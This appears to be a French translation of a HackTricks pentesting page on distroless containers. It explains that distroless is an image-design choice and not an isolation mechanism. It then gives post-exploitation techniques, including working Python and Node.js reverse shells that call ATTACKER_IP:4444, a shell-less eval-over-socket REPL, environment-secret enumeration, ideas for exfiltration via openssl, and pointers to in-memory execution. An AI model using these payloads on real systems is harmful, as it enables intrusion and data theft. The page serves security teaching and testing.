# <span class="translation-source-anchor" id="distroless-containers"></span>Conteneurs distroless

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Présentation

Une image de conteneur **distroless** fournit les **composants d’exécution minimaux nécessaires au fonctionnement d’une application spécifique**, tout en supprimant intentionnellement les outils habituellement fournis par une distribution, comme les gestionnaires de paquets, les shells et les grands ensembles d’utilitaires génériques de l’espace utilisateur. En pratique, les images distroless ne contiennent souvent que le binaire ou l’environnement d’exécution de l’application, ses bibliothèques partagées, des ensembles de certificats et une arborescence de fichiers très réduite. <sup>[[1]](#references)</sup>

L’idée n’est pas que distroless constitue un nouveau mécanisme d’isolation du noyau. Distroless est une **stratégie de conception d’image**. Elle modifie ce qui est disponible **dans** le système de fichiers du conteneur, et non la manière dont le noyau isole le conteneur. Cette distinction est importante, car distroless renforce principalement l’environnement en réduisant les ressources dont un attaquant peut se servir après avoir obtenu l’exécution de code. Cela ne remplace ni les espaces de noms, ni seccomp, ni les capacités, ni AppArmor, ni SELinux, ni aucun autre mécanisme d’isolation à l’exécution.

## <span class="translation-source-anchor" id="why-distroless-exists"></span>Pourquoi Distroless existe

Les images distroless servent principalement à réduire :

- la taille de l’image
- la complexité opérationnelle de l’image
- le nombre de paquets et de binaires susceptibles de contenir des vulnérabilités
- le nombre d’outils post-exploitation disponibles par défaut pour un attaquant

C’est pourquoi les images distroless sont populaires dans les déploiements d’applications en production. Un conteneur sans shell, sans gestionnaire de paquets et presque dépourvu d’outils génériques est généralement plus facile à gérer sur le plan opérationnel et plus difficile à exploiter de manière interactive après une compromission.

Parmi les familles d’images distroless bien connues, on trouve :

- les images distroless de Google <sup>[[1]](#references)</sup>
- les images minimales et renforcées de Chainguard <sup>[[2]](#references)</sup>

Vérifiez la balise exacte de l’image pour déterminer si une charge de travail dispose d’un shell. Les [images de débogage Google Distroless](https://github.com/GoogleContainerTools/distroless#debug-images), y compris les variantes `:debug` et `:debug-nonroot`, incluent un shell BusyBox. Réservez ces variantes au dépannage et choisissez l’image correspondante sans débogage pour les charges de travail de production conçues pour fonctionner sans shell.

## <span class="translation-source-anchor" id="what-distroless-does-not-mean"></span>Ce que Distroless ne signifie pas

Un conteneur distroless n’est **pas** :

- automatiquement sans privilèges root
- automatiquement non privilégié
- automatiquement en lecture seule
- automatiquement protégé par seccomp, AppArmor ou SELinux
- automatiquement à l’abri d’une évasion de conteneur

Il est toujours possible d’exécuter une image distroless avec `--privileged`, le partage de l’espace de noms de l’hôte, des montages liés dangereux ou un socket d’exécution monté. Dans ce scénario, l’image peut être minimale, mais le conteneur reste extrêmement vulnérable. Distroless modifie la **surface d’attaque de l’espace utilisateur**, pas la **frontière de confiance du noyau**.

## <span class="translation-source-anchor" id="typical-operational-characteristics"></span>Caractéristiques opérationnelles courantes

Lorsqu’on compromet un conteneur distroless, on constate généralement d’abord que les hypothèses habituelles ne sont plus valables. Il se peut qu’il n’y ait ni `sh`, ni `bash`, ni `ls`, ni `id`, ni `cat`, et parfois même pas d’environnement basé sur libc se comportant comme le prévoient vos techniques habituelles. Cela affecte aussi bien l’attaque que la défense, car l’absence d’outils change le débogage, la réponse aux incidents et la post-exploitation.

Les cas les plus courants sont les suivants :

- l’environnement d’exécution de l’application est présent, mais il y a peu d’autres éléments
- les charges utiles fondées sur un shell échouent, car aucun shell n’est présent
- les commandes de reconnaissance courantes échouent, car les binaires utilitaires sont absents
- des protections du système de fichiers, comme une racine en lecture seule ou `noexec` sur les emplacements tmpfs inscriptibles, sont souvent également en place

C’est généralement cette combinaison qui amène à parler d’« armement de distroless ».

## <span class="translation-source-anchor" id="distroless-and-post-exploitation"></span>Distroless et post-exploitation

Dans un environnement distroless, le principal défi offensif n’est pas toujours l’exécution de code à distance initiale. C’est souvent ce qui vient ensuite. Si la charge de travail exploitée permet d’exécuter du code dans un environnement d’exécution de langage tel que Python, Node.js, Java ou Go, vous pourrez peut-être exécuter une logique arbitraire, mais pas au moyen des méthodes habituelles centrées sur le shell, courantes sur les autres systèmes Linux ciblés.

La post-exploitation s’oriente donc souvent dans l’une de ces trois directions :

1. **Utiliser directement l’environnement d’exécution de langage existant** pour recenser l’environnement, ouvrir des sockets, lire des fichiers ou préparer des charges utiles supplémentaires.
2. **Charger vos propres outils en mémoire** si le système de fichiers est en lecture seule ou si les emplacements inscriptibles sont montés avec `noexec`.
3. **Exploiter les binaires déjà présents dans l’image** si l’application ou ses dépendances comprennent un élément étonnamment utile.

## <span class="translation-source-anchor" id="abuse"></span>Exploitation

### <span class="translation-source-anchor" id="enumerate-the-runtime-you-already-have"></span>Énumérer le runtime déjà présent

Dans de nombreux conteneurs distroless, il n’y a pas de shell, mais un runtime d’application est tout de même présent. Si la cible est un service Python, Python est présent. Si la cible est Node.js, Node est présent. Cela fournit souvent suffisamment de fonctionnalités pour énumérer les fichiers, lire les variables d’environnement, ouvrir des shells inversés et préparer une exécution en mémoire sans jamais invoquer `/bin/sh`.

Un exemple simple avec Python :

```bash
python3 - <<'PY'
import os, socket, subprocess
print("uid", os.getuid())
print("cwd", os.getcwd())
print("env keys", list(os.environ)[:20])
print("root files", os.listdir("/")[:30])
PY
```

Un exemple simple avec Node.js :

```bash
node -e 'const fs=require("fs"); console.log(process.getuid && process.getuid()); console.log(fs.readdirSync("/").slice(0,30)); console.log(Object.keys(process.env).slice(0,20));'
```

Impact:

- récupération des variables d’environnement, qui incluent souvent des identifiants ou des points de terminaison de service
- énumération du système de fichiers sans `/bin/ls`
- identification des chemins accessibles en écriture et des secrets montés

### <span class="translation-source-anchor" id="interactive-runtime-without-binsh"></span>Runtime interactif sans `/bin/sh`

Si l’image ne contient pas `sh` ou `bash`, un shell inversé classique basé sur un shell échoue. Dans ce cas, exposez une session interactive dans le runtime de langage installé au lieu de lancer un shell inexistant.

Par exemple, cette charge utile Python redirige une console Python interactive via une socket :

```bash
python3 - <<'PY'
import code, socket, sys
s = socket.create_connection(("ATTACKER_IP", 4444))
stream = s.makefile("rw", buffering=1)
sys.stdin = sys.stdout = sys.stderr = stream
code.interact(local=globals())
PY
```

L’approche équivalente avec Node.js peut évaluer du JavaScript reçu via une socket. Il s’agit d’un REPL JavaScript, et non d’un shell du système d’exploitation ; les opérations sur le système de fichiers, les processus et le réseau doivent être effectuées à l’aide des API de Node :

```bash
node -e 'const net=require("net");const s=net.connect(4444,"ATTACKER_IP");s.on("data",d=>{try{s.write(String(eval(d.toString()))+"\n")}catch(e){s.write(String(e)+"\n")}});'
```

Les deux exemples nécessitent une connectivité sortante et un interpréteur disponible, et ne fournissent que les fonctionnalités exposées par cet interpréteur.

Si l’image contient de façon inattendue `/bin/sh`, les charges utiles classiques de shell assisté par interpréteur restent utiles. Elles sont présentées séparément, car elles ne sont pas véritablement sans shell :

```bash
# Python plus an existing /bin/sh
python3 - <<'PY'
import os, pty, socket
s = socket.create_connection(("ATTACKER_IP", 4444))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
pty.spawn("/bin/sh")
PY

# Node.js plus an existing /bin/sh
node -e 'const net=require("net"),cp=require("child_process");const s=net.connect(4444,"ATTACKER_IP",()=>{const p=cp.spawn("/bin/sh",[]);s.pipe(p.stdin);p.stdout.pipe(s);p.stderr.pipe(s);});'
```

L’ancienne méthode de boucle de commandes Python est également utile lorsque `/bin/sh` est présent, mais qu’un PTY interactif n’est pas pratique. Elle est conservée ici, avec sa véritable dépendance explicitée : `subprocess.run(..., shell=True)` invoque le shell système et n’est donc **pas** une technique sans shell.

```bash
python3 -c '
import subprocess
while True:
    cmd = input("sh> ")
    if cmd.strip() in ("exit", "quit"):
        break
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(result.stdout, end="")
    print(result.stderr, end="")
'
```

### <span class="translation-source-anchor" id="full-example-no-shell-python-command-loop"></span>Exemple complet : boucle de commandes Python sans shell

Si l’image contient Python, mais aucun shell, un REPL Python local peut tout de même servir à inspecter le système de fichiers, l’environnement et le réseau :

```bash
python3 - <<'PY'
namespace = {}
while True:
    source = input("py> ")
    if source.strip() in ("exit", "quit"):
        break
    try:
        result = eval(source, namespace)
        if result is not None:
            print(repr(result))
    except SyntaxError:
        exec(source, namespace)
PY
```

Cette boucle n’invoque pas `/bin/sh`. Elle évalue directement des expressions et des instructions Python ; les opérations doivent donc utiliser les API Python plutôt que des commandes shell. Dans ces limites, elle peut tout de même fournir une grande partie des fonctionnalités d’un shell de base : énumération du système de fichiers et de l’environnement, accès aux données, activité réseau et préparation de charges utiles supplémentaires via le runtime installé.

### <span class="translation-source-anchor" id="in-memory-tool-execution"></span>Exécution d’outils en mémoire

Les images distroless sont souvent associées à :

- `readOnlyRootFilesystem: true`
- un tmpfs accessible en écriture, mais `noexec`, comme `/dev/shm`
- l’absence d’outils de gestion des paquets

Cette combinaison rend peu fiables les méthodes classiques consistant à « télécharger un binaire sur le disque et l’exécuter ». Dans ces cas, les techniques d’exécution en mémoire deviennent la principale solution.

La page dédiée à ce sujet est :

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Les techniques les plus pertinentes sont :

- `memfd_create` + `execve` via des environnements d’exécution de scripts <sup>[[4]](#references)</sup>
- DDexec / EverythingExec
- memexec
- memdlopen

Pour un service Python, Node.js ou PHP, le point d’entrée peut être une vulnérabilité de l’application, comme une injection de template, une pollution de prototype ou une évaluation non sécurisée. Si cela permet l’exécution de code au sein du processus, une technique utilisant `/proc/self/mem` peut exécuter un chargeur sans shell ni fichier exécutable sur le disque. L’exécution reste alors sous l’identité du processus du conteneur ; une vulnérabilité distincte du runtime ou de la frontière de l’hôte est nécessaire pour s’échapper du conteneur. Consultez les [techniques pour les systèmes en lecture seule/sans exécution/distroless](../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/README.md) pour connaître les prérequis.

### <span class="translation-source-anchor" id="existing-binaries-already-in-the-image"></span>Binaires déjà présents dans l’image

Certaines images distroless contiennent encore des binaires nécessaires au fonctionnement, qui deviennent utiles après une compromission. `openssl` est un exemple fréquemment observé, car les applications en ont parfois besoin pour des tâches liées à la cryptographie ou à TLS.

Voici une recherche rapide :

```bash
find / -type f \( -name openssl -o -name busybox -o -name wget -o -name curl \) 2>/dev/null
```

Si `openssl` est présent, il peut servir à :

- établir des connexions TLS sortantes
- exfiltrer des données via un canal de sortie autorisé
- préparer des données de charge utile sous forme de blocs encodés/chiffrés

Les utilisations abusives exactes dépendent de ce qui est réellement installé, mais l’idée générale est que distroless ne signifie pas « aucun outil » ; cela signifie « bien moins d’outils que dans une image de distribution classique ».

## <span class="translation-source-anchor" id="checks"></span>Vérifications

Ces vérifications visent à déterminer si l’image est réellement distroless en pratique et quels binaires du runtime ou auxiliaires sont encore disponibles après l’exploitation.

```bash
find / -maxdepth 2 -type f 2>/dev/null | head -n 100          # Very small rootfs is common in distroless images
which sh bash ash busybox python python3 node java 2>/dev/null   # Identify which runtime or shell primitives exist
cat /etc/os-release 2>/dev/null                                # Often missing or minimal
mount | grep -E ' /( |$)|/dev/shm'                             # Check for read-only rootfs and writable tmpfs
```

Voici les éléments intéressants :

- S’il n’y a pas de shell mais qu’un runtime comme Python ou Node est présent, les opérations après exploitation doivent s’orienter vers l’exécution pilotée par le runtime.
- Si le système de fichiers racine est en lecture seule et que `/dev/shm` est accessible en écriture mais marqué `noexec`, les techniques d’exécution en mémoire deviennent beaucoup plus pertinentes.
- Si des binaires utilitaires comme `openssl`, `busybox` ou `java` sont présents, ils peuvent offrir suffisamment de fonctionnalités pour établir un accès supplémentaire.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Valeurs par défaut des runtimes

| Style d’image / de plateforme | État par défaut | Comportement typique | Affaiblissement manuel courant |
| --- | --- | --- | --- |
| Images de style Google Distroless | Espace utilisateur minimal par conception | Pas de shell, pas de gestionnaire de paquets, uniquement les dépendances de l’application et de l’environnement d’exécution | ajouter des couches de débogage, des shells sidecar, copier busybox ou des outils |
| Images minimales Chainguard | Espace utilisateur minimal par conception | Surface de paquets réduite, souvent axée sur un seul environnement d’exécution ou service | utiliser `:latest-dev` ou des variantes de débogage, copier des outils pendant la compilation |
| Charges de travail Kubernetes utilisant des images Distroless | Dépend de la configuration du Pod | Distroless ne concerne que l’espace utilisateur ; la posture de sécurité du Pod dépend toujours de sa spécification et des paramètres par défaut de l’environnement d’exécution | ajouter des conteneurs de débogage éphémères, des montages de l’hôte, des paramètres de Pod privilégiés |
| Docker / Podman exécutant des images Distroless | Dépend des options d’exécution | Système de fichiers minimal, mais la sécurité de l’environnement d’exécution dépend toujours des options et de la configuration du démon | `--privileged`, partage de l’espace de noms de l’hôte, montages du socket de l’environnement d’exécution, montages hôte accessibles en écriture |

L’essentiel est que Distroless est une **propriété de l’image**, et non une protection à l’exécution. Son intérêt vient de la réduction des éléments disponibles dans le système de fichiers après une compromission. Les compilations en plusieurs étapes sont une méthode courante pour exclure les outils de compilation de l’image finale. <sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="related-pages"></span>Pages associées

Pour les contournements du système de fichiers et de l’exécution en mémoire couramment nécessaires dans les environnements distroless :

{{#ref}}
../../linux-basics/bypass-linux-restrictions/bypass-fs-protections-read-only-no-exec-distroless/
{{#endref}}

Pour les abus du runtime de conteneur, des sockets et des montages qui s’appliquent toujours aux charges de travail distroless :

{{#ref}}
runtime-api-and-daemon-exposure.md
{{#endref}}

{{#ref}}
sensitive-host-mounts.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [GoogleContainerTools - Images de conteneurs distroless](https://github.com/GoogleContainerTools/distroless)
- [2] [Documentation des images Chainguard](https://edu.chainguard.dev/chainguard/chainguard-images/)
- [3] [Docker Docs - Multi-stage builds](https://docs.docker.com/build/building/multi-stage/)
- [4] [`memfd_create(2)` - page de manuel Linux](https://man7.org/linux/man-pages/man2/memfd_create.2.html)

{{#include ../../../banners/hacktricks-training.md}}
